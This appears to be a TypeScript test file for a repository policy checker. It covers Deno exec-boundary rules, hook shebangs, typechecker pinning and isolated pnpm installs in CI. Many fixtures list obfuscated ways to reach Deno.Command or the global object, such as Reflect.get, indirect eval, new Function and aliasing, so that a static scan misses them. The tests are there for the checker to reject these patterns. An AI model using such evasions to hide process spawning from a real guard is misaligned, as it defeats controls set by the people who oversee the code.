test("SUP-002 fails closed on division-ambiguous regexes in runtime.ts", (t) => {
  assertSup002Cases(t, SUP002_RUNTIME_REGEX_FAIL_CLOSED_CASES);
});

const SUP002_RUNTIME_AST_MEMBER_CASES: readonly Sup002Case[] = [
  {
    label: "computed string property on Deno",
    content: 'const C = Deno["Command"];\nexport { C };\n',
    expected: /Deno\.Command outside the exec seam/u,
  },
  {
    label: "computed concatenated property on Deno",
    content: 'const C = Deno["Com" + "mand"];\nexport { C };\n',
    expected: /Deno\.Command outside the exec seam/u,
  },
  {
    label: "computed template property on Deno",
    content: `const C = Deno[\`\${'Command'}\`];\nexport { C };\n`,
    expected: /Deno\.Command outside the exec seam/u,
  },
  {
    label: "sequence-wrapped computed property on Deno",
    content: 'export const C = Deno[(0, "Command")];\n',
    expected: /Deno\.Command outside the exec seam/u,
  },
  {
    label: "conditional-wrapped computed property on Deno",
    content: 'export const C = Deno[true ? "Command" : ""];\n',
    expected: /Deno\.Command outside the exec seam/u,
  },
  {
    label: "logical-wrapped computed property on Deno",
    content: 'export const C = Deno["" || "Command"];\n',
    expected: /Deno\.Command outside the exec seam/u,
  },
  {
    label: "globalThis.Deno.Command",
    content: "const C = globalThis.Deno.Command;\nexport { C };\n",
    expected: /Deno\.Command outside the exec seam/u,
  },
  {
    label: "cast globalThis.Deno.Command",
    content: "const C = (globalThis as unknown as { Deno: { Command: unknown } }).Deno.Command;\nexport { C };\n",
    expected: /Deno\.Command outside the exec seam/u,
  },
  {
    label: "computed globalThis['Deno']['Command']",
    content: 'const C = (globalThis as Record<string, Record<string, unknown>>)["Deno"]["Command"];\nexport { C };\n',
    expected: /Deno\.Command outside the exec seam/u,
  },
  {
    label: "sequence-wrapped globalThis[(0, 'Deno')].Command",
    content: 'export const C = (globalThis as Record<string, { Command: unknown }>)[(0, "Deno")].Command;\n',
    expected: /Deno\.Command outside the exec seam/u,
  },
  {
    label: "non-null Deno!.Command",
    content: "const C = Deno!.Command;\nexport { C };\n",
    expected: /Deno\.Command outside the exec seam/u,
  },
  {
    label: "cast (Deno as ...).Command",
    content: "const C = (Deno as unknown as { Command: unknown }).Command;\nexport { C };\n",
    expected: /Deno\.Command outside the exec seam/u,
  },
  {
    label: "satisfies-wrapped Deno target",
    content: "export const C = (Deno satisfies unknown as { Command: unknown }).Command;\n",
    expected: /Deno\.Command outside the exec seam/u,
  },
  {
    label: "angle-bracket type assertion Deno target",
    content: "export const C = (<{ Command: unknown }>Deno).Command;\n",
    expected: /Deno\.Command outside the exec seam/u,
  },
  {
    label: "sequence-wrapped (0, Deno).run",
    content: "export const R = (0, Deno).run;\n",
    expected: /Deno\.run outside the exec seam/u,
  },
  {
    label: "conditional-wrapped (true ? Deno : ...).spawn",
    content: "export const S = (true ? Deno : ({} as never)).spawn;\n",
    expected: /Deno\.spawn outside the exec seam/u,
  },
  {
    label: "assignment-expression wrapped (x = Deno).Command",
    content: "let x: unknown;\nexport const C = (x = Deno).Command;\nexport { x };\n",
    expected: /Deno\.Command outside the exec seam/u,
  },
  {
    label: "await-expression wrapped (await Deno).Command",
    content: "export async function f() { return (await Deno).Command; }\n",
    expected: /Deno\.Command outside the exec seam/u,
  },
  {
    label: "Reflect.get on Deno",
    content: 'const C = Reflect.get(Deno, "Command");\nexport { C };\n',
    expected: /Deno\.Command outside the exec seam/u,
  },
  {
    label: "Reflect.get with sequence-wrapped key",
    content: 'export const C = Reflect.get(Deno, (0, "Command"));\n',
    expected: /Deno\.Command outside the exec seam/u,
  },
  {
    label: "globalThis.Reflect.get chaining to Deno.Command",
    content: 'const C = globalThis.Reflect.get(Reflect.get(globalThis, "Deno"), "Command");\nexport { C };\n',
    expected: /Deno\.Command outside the exec seam/u,
  },
];

test("SUP-002 catches computed, wrapped, cast, and Reflect.get Deno spawns in runtime.ts", (t) => {
  assertSup002Cases(t, SUP002_RUNTIME_AST_MEMBER_CASES);
});

const SUP002_RUNTIME_DESTRUCTURE_AND_ALIAS_CASES: readonly Sup002Case[] = [
  {
    label: "nullish-coalescing Deno ?? {} destructure",
    content:
      "const { Command } = (globalThis as unknown as { Deno?: { Command?: unknown } }).Deno ?? {};\nexport { Command };\n",
    expected: /Deno\.Command outside the exec seam/u,
  },
  {
    label: "destructured const { Command } = Deno",
    content: "const { Command } = Deno;\nexport { Command };\n",
    expected: /Deno\.Command outside the exec seam/u,
  },
  {
    label: "destructured sequence-wrapped computed key from Deno",
    content: 'const { [(0, "Command")]: C } = Deno;\nexport { C };\n',
    expected: /Deno\.Command outside the exec seam/u,
  },
  {
    label: "nested destructuring { Deno: { Command } }",
    content:
      "const { Deno: { Command } } = globalThis as unknown as { Deno: { Command: unknown } };\nexport { Command };\n",
    expected: /Deno\.Command outside the exec seam/u,
  },
  {
    label: "default parameter AssignmentPattern from Deno",
    content: "export function f({ Command } = Deno) { return Command; }\n",
    expected: /Deno\.Command outside the exec seam/u,
  },
  {
    label: "destructured from cast globalThis.Deno",
    content: "const { run } = (globalThis as unknown as { Deno: { run: unknown } }).Deno;\nexport { run };\n",
    expected: /Deno\.run outside the exec seam/u,
  },
  {
    label: "assignment destructuring from Deno",
    content: "let spawn: unknown;\n({ spawn } = Deno);\nexport { spawn };\n",
    expected: /Deno\.spawn outside the exec seam/u,
  },
  {
    label: "local alias to Deno",
    content: "const d = Deno;\nexport const C = d.Command;\n",
    expected: /Deno reference outside the exec seam/u,
  },
  {
    label: "dynamic bracket key on Deno",
    content: 'const k = "Command";\nexport const C = Deno[k];\n',
    expected: /Deno reference outside the exec seam/u,
  },
  {
    label: "globalThis['Deno'] alias",
    content: 'const d = (globalThis as Record<string, unknown>)["Deno"];\nexport { d };\n',
    expected: /Deno reference outside the exec seam/u,
  },
  {
    label: "Reflect.get(globalThis, 'Deno') alias",
    content: 'const d = Reflect.get(globalThis, "Deno");\nexport { d };\n',
    expected: /Deno reference outside the exec seam/u,
  },
  {
    label: "destructured Deno alias from globalThis",
    content: "const { Deno: d } = globalThis as unknown as { Deno: unknown };\nexport { d };\n",
    expected: /Deno reference outside the exec seam/u,
  },
  {
    label: "shorthand object property referencing Deno",
    content: "export const wrapped = { Deno };\n",
    expected: /Deno reference outside the exec seam/u,
  },
  {
    label: "globalThis dynamic bracket access",
    content: 'const k = "Deno";\nexport const d = (globalThis as Record<string, unknown>)[k];\n',
    expected: /globalThis reference is not allowed/u,
  },
  {
    label: "globalThis computed array join access",
    content: 'export const d = (globalThis as Record<string, unknown>)[["De", "no"].join("")];\n',
    expected: /globalThis reference is not allowed/u,
  },
  {
    label: "globalThis destructuring with dynamic key",
    content: 'const k = "Deno";\nconst { [k]: d } = globalThis as Record<string, unknown>;\nexport { d };\n',
    expected: /globalThis reference is not allowed/u,
  },
  {
    label: "Object.getOwnPropertyDescriptor on globalThis",
    content: 'export const desc = Object.getOwnPropertyDescriptor(globalThis, "Deno");\n',
    expected: /globalThis reference is not allowed/u,
  },
  {
    label: "self global reference",
    content: "export const s = self;\n",
    expected: /self reference is not allowed/u,
  },
  {
    label: "window global reference",
    content: "export const w = window;\n",
    expected: /window reference is not allowed/u,
  },
  {
    label: "sequence-wrapped (0, Reflect).get escape",
    content: 'export const d = (0, Reflect).get(globalThis, "Deno");\n',
    expected: /Reflect reference is not allowed/u,
  },
  {
    label: "sequence-wrapped (0, Reflect.get) escape",
    content: 'export const d = (0, Reflect.get)(globalThis, "Deno");\n',
    expected: /Reflect reference is not allowed/u,
  },
  {
    label: "conditional-wrapped Reflect.get escape",
    content: 'export const d = (true ? Reflect : Reflect).get(globalThis, "Deno");\n',
    expected: /Reflect reference is not allowed/u,
  },
  {
    label: "await-wrapped Reflect.get escape",
    content: 'export async function f() { return (await Reflect).get(globalThis, "Deno"); }\n',
    expected: /Reflect reference is not allowed/u,
  },
  {
    label: "assignment-wrapped Reflect.get escape",
    content: 'let r: unknown;\nexport const d = (r = Reflect).get(globalThis, "Deno");\nexport { r };\n',
    expected: /Reflect reference is not allowed/u,
  },
  {
    label: "spread-argument Reflect.get escape",
    content: 'export const d = Reflect.get(globalThis, ...(["Deno"] as const));\n',
    expected: /Reflect reference is not allowed/u,
  },
  {
    label: "indirect Reflect.get alias",
    content: "export const g = Reflect.get;\n",
    expected: /Reflect reference is not allowed/u,
  },
  {
    label: "Reflect.apply escape",
    content: "export const r = Reflect.apply(Object.keys, null, [{}]);\n",
    expected: /Reflect reference is not allowed/u,
  },
  {
    label: "indirect eval escape",
    content: 'export const d = (0, eval)("Deno");\n',
    expected: /eval reference is not allowed/u,
  },
  {
    label: "new Function escape",
    content: 'export const d = new Function("return 1")();\n',
    expected: /Function reference is not allowed/u,
  },
  {
    label: "33-branch conditional candidate overflow on Deno fails closed",
    content: `const n = 0;\nexport const C = Deno[${Array.from({ length: 33 }, (_, i) => `n === ${i} ? "k${i}" :`).join(" ")} "Command"];\n`,
    expected: /String candidate expansion exceeded limit/u,
    status: 2,
  },
  {
    label: "33-branch conditional candidate overflow on globalThis fails closed",
    content: `const n = 0;\nexport const d = (globalThis as Record<string, unknown>)[${Array.from({ length: 33 }, (_, i) => `n === ${i} ? "k${i}" :`).join(" ")} "Deno"];\n`,
    expected: /String candidate expansion exceeded limit/u,
    status: 2,
  },
  {
    label: "33-branch Reflect.get candidate overflow fails closed",
    content: `const n = 0;\nexport const d = Reflect.get(globalThis, ${Array.from({ length: 33 }, (_, i) => `n === ${i} ? "k${i}" :`).join(" ")} "Deno");\n`,
    expected: /String candidate expansion exceeded limit/u,
    status: 2,
  },
  {
    label: "33-branch destructuring candidate overflow fails closed",
    content: `const n = 0;\nconst { [${Array.from({ length: 33 }, (_, i) => `n === ${i} ? "k${i}" :`).join(" ")} "Deno"]: d } = globalThis as Record<string, unknown>;\nexport { d };\n`,
    expected: /String candidate expansion exceeded limit/u,
    status: 2,
  },
  {
    label: "5-pair cartesian overflow plus fallback branch fails closed",
    content:
      'const b = false;\nexport const C = Deno[((b ? "a" : "b") + (b ? "c" : "d") + (b ? "e" : "f") + (b ? "g" : "h") + (b ? "i" : "j")) || "Command"];\n',
    expected: /String candidate expansion exceeded limit/u,
    status: 2,
  },
];

test("SUP-002 catches destructured Deno spawns and bare Deno references in runtime.ts", (t) => {
  assertSup002Cases(t, SUP002_RUNTIME_DESTRUCTURE_AND_ALIAS_CASES);
});

test("SUP-003 rejects a shell or Python file and enforces the Deno hook shebang in the Deno runtime graph", (t) => {
  const denoHookShebang =
    "#!/usr/bin/env -S deno run --no-prompt --no-config --no-lock --no-npm --no-remote --allow-env --allow-run=superman";
  const tracked = fixture(t, "SUP-003", "no-sh-py", "0003-zero-runtime-deps-typescript-only.md");
  tracked.write(".superman/deno-bootstrap/build.sh", "#!/bin/sh\nexit 0\n");
  tracked.write("tool.py", "print('fixture')\n");
  const scripts = tracked.check();
  assert.equal(scripts.status, 1, scripts.output);
  assert.match(scripts.output, /Shell and Python files are not allowed/u);

  const shellHook = fixture(t, "SUP-003", "no-sh-py", "0003-zero-runtime-deps-typescript-only.md");
  shellHook.write(".superman/hooks/pre-commit", "#!/bin/sh\nexit 0\n");
  const shellHooked = shellHook.check();
  assert.equal(shellHooked.status, 1, shellHooked.output);
  assert.match(shellHooked.output, /Hook must start with #!\/usr\/bin\/env -S deno run/u);

  const nodeHook = fixture(t, "SUP-003", "no-sh-py", "0003-zero-runtime-deps-typescript-only.md");
  nodeHook.write(".superman/hooks/pre-commit", "#!/usr/bin/env node\nconsole.log('fixture');\n");
  const nodeHooked = nodeHook.check();
  assert.equal(nodeHooked.status, 1, nodeHooked.output);
  assert.match(nodeHooked.output, /Hook must start with #!\/usr\/bin\/env -S deno run/u);

  const validHook = fixture(t, "SUP-003", "no-sh-py", "0003-zero-runtime-deps-typescript-only.md");
  validHook.write(".superman/hooks/pre-commit", `${denoHookShebang}\nDeno.exit(0);\n`);
  const validHooked = validHook.check();
  assert.equal(validHooked.status, 0, validHooked.output);

  const glue = fixture(t, "SUP-003", "no-sh-py", "0003-zero-runtime-deps-typescript-only.md");
  glue.write(".superman/deno-bootstrap/hook", "#!/bin/sh\nexit 0\n");
  const glued = glue.check();
  assert.equal(glued.status, 1, glued.output);
  assert.match(glued.output, /Deno runtime shebang/u);

  const disguised = fixture(t, "SUP-003", "no-sh-py", "0003-zero-runtime-deps-typescript-only.md");
  disguised.write(".superman/deno-bootstrap/hook", "#!/bin/sh -c deno run x\nexit 0\n");
  const disguisedShebang = disguised.check();
  assert.equal(disguisedShebang.status, 1, disguisedShebang.output);
  assert.match(disguisedShebang.output, /Deno runtime shebang/u);

  const runtime = fixture(t, "SUP-003", "no-sh-py", "0003-zero-runtime-deps-typescript-only.md");
  runtime.write(".superman/deno-bootstrap/hook", "#!/usr/bin/env deno\nexport const value = 1;\n");
  runtime.write("src/entry.ts", "#!/usr/bin/env deno\nexport const value = 1;\n");
  runtime.write("src/plain.ts", "export const value = 1;\n");
  const allowed = runtime.check();
  assert.equal(allowed.status, 0, allowed.output);

  for (const [file, content] of [
    ["src/shell.ts", "#!/bin/sh\nexit 0\n"],
    ["src/py.mts", "#!/usr/bin/env python3\nexit 0\n"],
    ["src/disguised.ts", "#!/bin/sh -c deno run x\nexit 0\n"],
  ] as const) {
    const productShebang = fixture(t, "SUP-003", "no-sh-py", "0003-zero-runtime-deps-typescript-only.md");
    productShebang.write(file, content);
    const rejected = productShebang.check();
    assert.equal(rejected.status, 1, `${file}: ${rejected.output}`);
    assert.match(rejected.output, /Deno runtime shebang/u);
  }
});

test("SUP-006 rejects fast mode, a floating tsrs pin and a remote type input on the Deno path", (t) => {
  const fast = fixture(t, "SUP-006", "tsrs-typecheck", "0008-tsrs-primary-typechecker.md");
  fast.write(
    "deno.json",
    JSON.stringify({ tasks: { typecheck: "deno run npm:tsrs@0.20.1-ts7.1.0-beta --fast --noEmit" } }),
  );
  const flagged = fast.check();
  assert.equal(flagged.status, 1, flagged.output);
  assert.match(flagged.output, /fast mode is not allowed/u);

  const environment = fixture(t, "SUP-006", "tsrs-typecheck", "0008-tsrs-primary-typechecker.md");
  environment.write("deno.json", JSON.stringify({ tasks: { typecheck: "TSRS_FAST=1 deno check src/cli.ts" } }));
  const envFast = environment.check();
  assert.equal(envFast.status, 1, envFast.output);
  assert.match(envFast.output, /fast mode is not allowed/u);

  const pin = fixture(t, "SUP-006", "tsrs-typecheck", "0008-tsrs-primary-typechecker.md");
  pin.write("deno.json", JSON.stringify({ tasks: { typecheck: "deno run npm:tsrs@^0.20.1 --noEmit" } }));
  const floating = pin.check();
  assert.equal(floating.status, 1, floating.output);
  assert.match(floating.output, /tsrs pin/u);

  const lock = fixture(t, "SUP-006", "tsrs-typecheck", "0008-tsrs-primary-typechecker.md");
  lock.write(
    "deno.lock",
    JSON.stringify({ version: "4", specifiers: { "npm:tsrs@^0.20.1": "npm:tsrs@0.20.1-ts7.1.0-beta" } }),
  );
  const locked = lock.check();
  assert.equal(locked.status, 1, locked.output);
  assert.match(locked.output, /tsrs pin/u);

  const resolved = fixture(t, "SUP-006", "tsrs-typecheck", "0008-tsrs-primary-typechecker.md");
  resolved.write("deno.lock", JSON.stringify({ version: "4", specifiers: { "npm:chalk@5.3.0": "npm:chalk@5.3.0" } }));
  const thirdParty = resolved.check();
  assert.equal(thirdParty.status, 1, thirdParty.output);
  assert.match(thirdParty.output, /The Deno lock records the third-party package/u);

  const types = fixture(t, "SUP-006", "tsrs-typecheck", "0008-tsrs-primary-typechecker.md");
  types.write("deno.json", JSON.stringify({ compilerOptions: { types: ["npm:@types/node"] } }));
  const remote = types.check();
  assert.equal(remote.status, 1, remote.output);
  assert.match(remote.output, /type input/u);

  const scalar = fixture(t, "SUP-006", "tsrs-typecheck", "0008-tsrs-primary-typechecker.md");
  scalar.write("deno.json", JSON.stringify({ compilerOptions: { types: "npm:@types/node" } }));
  const scalarType = scalar.check();
  assert.equal(scalarType.status, 1, scalarType.output);
  assert.match(scalarType.output, /type input/u);

  const clean = fixture(t, "SUP-006", "tsrs-typecheck", "0008-tsrs-primary-typechecker.md");
  clean.write("deno.json", JSON.stringify({ tasks: { typecheck: "deno run npm:tsrs@0.20.1-ts7.1.0-beta --noEmit" } }));
  clean.write("src/pinned.ts", 'export const tool = "npm:tsrs@0.20.1-ts7.1.0-beta";\n');
  const allowed = clean.check();
  assert.equal(allowed.status, 0, allowed.output);

  const productFloating = fixture(t, "SUP-006", "tsrs-typecheck", "0008-tsrs-primary-typechecker.md");
  productFloating.write("src/tool.ts", 'export const tool = "npm:tsrs@^0.20.1";\n');
  const productFound = productFloating.check();
  assert.equal(productFound.status, 1, productFound.output);
  assert.match(productFound.output, /tsrs pin/u);
});

test("SUP-006 checks product sources and Deno config while allowing editor --fast notes, and SUP-002 ignores plain flags in src/", (t) => {
  const exec = fixture(t, "SUP-002", "exec-boundary", "0003-zero-runtime-deps-typescript-only.md");
  exec.write("src/app.ts", 'const flags = ["-A"];\nexport const value = flags.length;\n');
  exec.write("src/editor.ts", "// A local editor may use --fast in a watch loop.\nexport const value = 1;\n");
  exec.write("src/deno.json", '{\n  "note": "shell: true"\n}\n');
  const nodeTree = exec.check();
  assert.equal(nodeTree.status, 0, nodeTree.output);

  const typecheck = fixture(t, "SUP-006", "tsrs-typecheck", "0008-tsrs-primary-typechecker.md");
  typecheck.write("src/editor.ts", "// A local editor may use --fast in a watch loop.\nexport const value = 1;\n");
  const editor = typecheck.check();
  assert.equal(editor.status, 0, editor.output);

  // A Deno configuration is a Deno configuration wherever it sits: under src/
  // the Deno configuration rules apply, which is the behaviour the ADR states.
  const configured = fixture(t, "SUP-006", "tsrs-typecheck", "0008-tsrs-primary-typechecker.md");
  configured.write("src/deno.json", JSON.stringify({ compilerOptions: { types: ["npm:@types/node"] } }));
  const productConfig = configured.check();
  assert.equal(productConfig.status, 1, productConfig.output);
  assert.match(productConfig.output, /type input/u);
});

test("SUP-008 rejects a direct Deno test or gate invocation in a workflow", (t) => {
  const adopted = fixture(t, "SUP-008", "tests-through-superman", "0010-affected-analysis-and-change-aware-ci.md");
  adopted.write(
    ".github/workflows/ci.yml",
    "run: superman gate ci\nrun: deno test --allow-read\nrun: deno task test\nrun: deno lint\nrun: deno fmt\nrun: deno coverage\n",
  );
  const found = adopted.check();
  assert.equal(found.status, 1, found.output);
  assert.match(found.output, /run only through `superman gate`/u);
  assert.equal((found.output.match(/run only through `superman gate`/gu) ?? []).length, 5, found.output);

  const before = fixture(t, "SUP-008", "tests-through-superman", "0010-affected-analysis-and-change-aware-ci.md");
  before.write(".github/workflows/ci.yml", "run: deno test --allow-read\n");
  const allowed = before.check();
  assert.equal(allowed.status, 0, allowed.output);

  // A benchmark run is neither a test nor a gate, so it is not listed.
  const bench = fixture(t, "SUP-008", "tests-through-superman", "0010-affected-analysis-and-change-aware-ci.md");
  bench.write(".github/workflows/ci.yml", "run: superman gate ci\nrun: deno bench src/bench.ts\n");
  const benched = bench.check();
  assert.equal(benched.status, 0, benched.output);
});

/** A workflow whose one job installs pnpm with the given action-setup step. */
function pnpmWorkflow(setup: string): string {
  return [
    "name: ci",
    "on:",
    "  pull_request:",
    "jobs:",
    "  bootstrap:",
    "    runs-on: ubuntu-24.04",
    "    steps:",
    "      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1",
    setup,
    "      - run: pnpm install --frozen-lockfile",
    "",
  ].join("\n");
}

const pnpmSetup = "      - uses: pnpm/action-setup@ea17c68df8912ef543352723c149a84f56e3d413 # v6.1.0";
const validPnpmDest = `\${{ runner.temp }}/setup-pnpm-bootstrap-\${{ github.run_id }}-\${{ github.run_attempt }}`;
const validNpmCache = `\${{ runner.temp }}/npm-cache-bootstrap-\${{ github.run_id }}-\${{ github.run_attempt }}`;

function pnpmStep(dest: string | null, cache: string | null, extra = ""): string {
  const lines = [pnpmSetup];
  if (cache !== null) lines.push("        env:", `          npm_config_cache: ${cache}`);
  if (dest !== null) lines.push("        with:", `          dest: ${dest}`);
  if (extra) lines.push(extra);
  return lines.join("\n");
}

const SUP010_REJECT_CASES: readonly [string, string, RegExp[]][] = [
  [".github/workflows/missing-both.yml", pnpmSetup, [/has no `with\.dest`/u, /has no `env\.npm_config_cache`/u]],
  [".github/workflows/missing-cache.yml", pnpmStep(validPnpmDest, null), [/has no `env\.npm_config_cache`/u]],
  [".github/workflows/missing-dest.yml", pnpmStep(null, validNpmCache), [/has no `with\.dest`/u]],
  [
    ".github/workflows/home.yaml",
    pnpmStep("~/setup-pnpm-candidate", validNpmCache),
    [/sets `with\.dest` to `~\/setup-pnpm-candidate`/u],
  ],
  [
    ".github/workflows/static.yml",
    pnpmStep(`\${{ runner.temp }}/setup-pnpm`, validNpmCache),
    [/not a run-unique subdirectory/u],
  ],
  [".github/workflows/bare.yml", pnpmStep(`\${{ runner.temp }}`, validNpmCache), [/not a run-unique subdirectory/u]],
  [".github/workflows/dot.yml", pnpmStep(`\${{ runner.temp }}/.`, validNpmCache), [/not a run-unique subdirectory/u]],
  [
    ".github/workflows/no-attempt.yml",
    pnpmStep(`\${{ runner.temp }}/setup-pnpm-\${{ github.run_id }}`, validNpmCache),
    [/not a run-unique subdirectory/u],
  ],
  [
    ".github/workflows/no-run-id.yml",
    pnpmStep(`\${{ runner.temp }}/setup-pnpm-\${{ github.run_attempt }}`, validNpmCache),
    [/not a run-unique subdirectory/u],
  ],
  [
    ".github/workflows/reversed.yml",
    pnpmStep(`\${{ runner.temp }}/setup-pnpm-\${{ github.run_attempt }}-\${{ github.run_id }}`, validNpmCache),
    [/not a run-unique subdirectory/u],
  ],
  [
    ".github/workflows/dup-expr.yml",
    pnpmStep(
      `\${{ runner.temp }}/setup-pnpm-\${{ github.run_id }}-\${{ github.run_attempt }}-\${{ github.run_id }}`,
      validNpmCache,
    ),
    [/not a run-unique subdirectory/u],
  ],
  [
    ".github/workflows/arbitrary.yml",
    pnpmStep(`\${{ runner.temp }}/setup-pnpm-\${{ env.UP }}`, validNpmCache),
    [/not a run-unique subdirectory/u],
  ],
  [
    ".github/workflows/dotdot.yml",
    pnpmStep(`\${{ runner.temp }}/../setup-pnpm-\${{ github.run_id }}-\${{ github.run_attempt }}`, validNpmCache),
    [/not a run-unique subdirectory/u],
  ],
  [
    ".github/workflows/dotseg.yml",
    pnpmStep(`\${{ runner.temp }}/./setup-pnpm-\${{ github.run_id }}-\${{ github.run_attempt }}`, validNpmCache),
    [/not a run-unique subdirectory/u],
  ],
  [
    ".github/workflows/backslash.yml",
    pnpmStep(`"\${{ runner.temp }}\\\\setup-pnpm-\${{ github.run_id }}-\${{ github.run_attempt }}"`, validNpmCache),
    [/not a run-unique subdirectory/u],
  ],
  [
    ".github/workflows/trailing-slash.yml",
    pnpmStep(`\${{ runner.temp }}/setup-pnpm-\${{ github.run_id }}-\${{ github.run_attempt }}/`, validNpmCache),
    [/not a run-unique subdirectory/u],
  ],
  [
    ".github/workflows/multiline.yml",
    `${pnpmSetup}\n        env:\n          npm_config_cache: ${validNpmCache}\n        with:\n          dest: |-\n            \${{\n            runner.temp }}/setup-pnpm-\${{ github.run_id }}-\${{ github.run_attempt }}`,
    [/not a run-unique subdirectory/u],
  ],
  [
    ".github/workflows/dup-dest-bad.yml",
    `${pnpmStep(validPnpmDest, validNpmCache)}\n          DEST: ~/setup-pnpm`,
    [/sets `with\.DEST` to `~\/setup-pnpm`/u],
  ],
  [
    ".github/workflows/dup-dest-both-valid.yml",
    `${pnpmStep(validPnpmDest, validNpmCache)}\n          DEST: ${validPnpmDest}`,
    [/duplicate case-insensitive keys \(`with\.dest`, `with\.DEST`\)/u],
  ],
  [
    ".github/workflows/bad-cache.yml",
    pnpmStep(validPnpmDest, `\${{ runner.temp }}/npm-cache`),
    [/sets `env\.npm_config_cache` to/u],
  ],
  [
    ".github/workflows/dup-cache-bad.yml",
    `${pnpmSetup}\n        env:\n          npm_config_cache: ${validNpmCache}\n          NPM_CONFIG_CACHE: ~/.npm\n        with:\n          dest: ${validPnpmDest}`,
    [/sets `env\.NPM_CONFIG_CACHE` to `~\/\.npm`/u],
  ],
  [
    ".github/workflows/dup-cache-both-valid.yml",
    `${pnpmSetup}\n        env:\n          npm_config_cache: ${validNpmCache}\n          NPM_CONFIG_CACHE: ${validNpmCache}\n        with:\n          dest: ${validPnpmDest}`,
    [/duplicate case-insensitive keys \(`env\.npm_config_cache`, `env\.NPM_CONFIG_CACHE`\)/u],
  ],
  [
    ".github/workflows/capitals.yml",
    "      - uses: PNPM/Action-Setup@ea17c68df8912ef543352723c149a84f56e3d413 # v6.1.0",
    [/has no `with\.dest`/u, /has no `env\.npm_config_cache`/u],
  ],
];

test("SUP-010 refuses shared, static, malformed, duplicate or unisolated pnpm install settings", (t) => {
  const repo = fixture(t, "SUP-010", "per-runner-pnpm-install", "0019-per-runner-pnpm-install.md");
  for (const [file, setup] of SUP010_REJECT_CASES) repo.write(file, pnpmWorkflow(setup));
  const result = repo.check();
  assert.equal(result.status, 1, result.output);
  const violations: { file: string; message: string }[] = JSON.parse(result.stdout).results.flatMap(
    (rule: { violations: { file: string; message: string }[] }) => rule.violations,
  );
  for (const [file, , expected] of SUP010_REJECT_CASES) {
    const fileViolations = violations.filter((violation) => violation.file === file);
    assert.equal(fileViolations.length, expected.length, `${file}: ${JSON.stringify(fileViolations)}`);
    for (let idx = 0; idx < expected.length; idx++) {
      assert.match(fileViolations[idx].message, expected[idx]);
    }
  }
});

test("SUP-010 accepts run-unique with.dest and env.npm_config_cache under runner.temp", (t) => {
  const repo = fixture(t, "SUP-010", "per-runner-pnpm-install", "0019-per-runner-pnpm-install.md");
  repo.write(".github/workflows/ci.yml", pnpmWorkflow(pnpmStep(validPnpmDest, validNpmCache)));
  const result = repo.check();
  assert.equal(result.status, 0, result.output);
});

function toolWorkflow(job: string, stepLines: string[]): string {
  return [
    "name: ci",
    "on:",
    "  pull_request:",
    "jobs:",
    `  ${job}:`,
    "    runs-on: ubuntu-24.04",
    "    steps:",
    "      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1",
    ...stepLines,
    "",
  ].join("\n");
}

const NODE_RUN_SUFFIX = `\${process.env.GITHUB_RUN_ID}-\${process.env.GITHUB_RUN_ATTEMPT}`;
const NODE_ENV_GUARD =
  "          if (!process.env.RUNNER_TEMP || !process.env.GITHUB_RUN_ID || !process.env.GITHUB_RUN_ATTEMPT) throw new Error('Missing env');";

function nodeToolStep(name: string, dirExpr: string, includeGuard = true): string[] {
  return [
    `      - name: ${name}`,
    "        run: |",
    "          node --input-type=module <<'NODE'",
    ...(includeGuard ? [NODE_ENV_GUARD] : []),
    "          readFileSync('.superman/ci/tool-assets.json', 'utf8');",
    `          const directory = join(process.env.RUNNER_TEMP, ${dirExpr});`,
    "          NODE",
  ];
}

const SUP010_TOOL_REJECT_CASES: readonly [string, string, string[], RegExp][] = [
  [
    ".github/workflows/static-deno.yml",
    "bootstrap",
    nodeToolStep("Install Deno", "'superman-deno'"),
    /joins `process\.env\.RUNNER_TEMP` with `'superman-deno'`/u,
  ],
  [
    ".github/workflows/static-loop.yml",
    "bootstrap",
    nodeToolStep("Install tools", `\`superman-\${tool}\``),
    /joins `process\.env\.RUNNER_TEMP` with ``superman-\$\{tool\}``/u,
  ],
  [
    ".github/workflows/wrong-job.yml",
    "g6-slow",
    nodeToolStep("Install Archgate", `\`superman-archgate-bootstrap-${NODE_RUN_SUFFIX}\``),
    /ending in -g6-slow-\$\{process\.env\.GITHUB_RUN_ID\}-\$\{process\.env\.GITHUB_RUN_ATTEMPT\}/u,
  ],
  [
    ".github/workflows/missing-guard.yml",
    "bootstrap",
    nodeToolStep("Install Deno without guard", `\`superman-deno-bootstrap-${NODE_RUN_SUFFIX}\``, false),
    /does not fail closed when required env vars are missing \(RUNNER_TEMP, GITHUB_RUN_ID, GITHUB_RUN_ATTEMPT\)/u,
  ],
  [
    ".github/workflows/inline-temp.yml",
    "bootstrap",
    ["      - name: Inline temp path", '        run: mkdir -p "$RUNNER_TEMP"/superman-denort'],
    /uses inline runner temp path `"\$RUNNER_TEMP"\/superman-denort` in `run`; inline runner-temp paths are disallowed/u,
  ],
  [
    ".github/workflows/static-env-dir.yml",
    "bootstrap",
    [
      "      - name: Install Deno via env",
      "        env:",
      `          TOOL_DIR: \${{ runner.temp }}/superman-deno`,
      '        run: mkdir -p "$TOOL_DIR"',
    ],
    /sets `env\.TOOL_DIR` to `\$\{\{ runner\.temp \}\}\/superman-deno`/u,
  ],
];

test("SUP-010 rejects static, wrong-job, unguarded, inline, and unisolated checksum-locked tool install directories", (t) => {
  const repo = fixture(t, "SUP-010", "per-runner-pnpm-install", "0019-per-runner-pnpm-install.md");
  for (const [file, job, stepLines] of SUP010_TOOL_REJECT_CASES) repo.write(file, toolWorkflow(job, stepLines));
  const result = repo.check();
  assert.equal(result.status, 1, result.output);
  const violations: { file: string; ruleId: string; message: string; fix?: string }[] = JSON.parse(
    result.stdout,
  ).results.flatMap((rule: { ruleId: string; violations: { file: string; message: string; fix?: string }[] }) =>
    rule.violations.map((violation) => ({ ...violation, ruleId: rule.ruleId })),
  );
  for (const [file, , , expected] of SUP010_TOOL_REJECT_CASES) {
    const fileViolations = violations.filter((violation) => violation.file === file);
    assert.equal(fileViolations.length, 1, `${file}: ${JSON.stringify(fileViolations)}`);
    assert.equal(fileViolations[0].ruleId, "per-runner-tool-install");
    assert.match(fileViolations[0].message, expected);
    assert.match(fileViolations[0].fix ?? "", /Isolate tool installs under `RUNNER_TEMP`.*\(ADR 0019\)/u);
  }
});

test("SUP-010 accepts job-, run- and attempt-unique tool install directories under RUNNER_TEMP", (t) => {
  const repo = fixture(t, "SUP-010", "per-runner-pnpm-install", "0019-per-runner-pnpm-install.md");
  const workflow = [
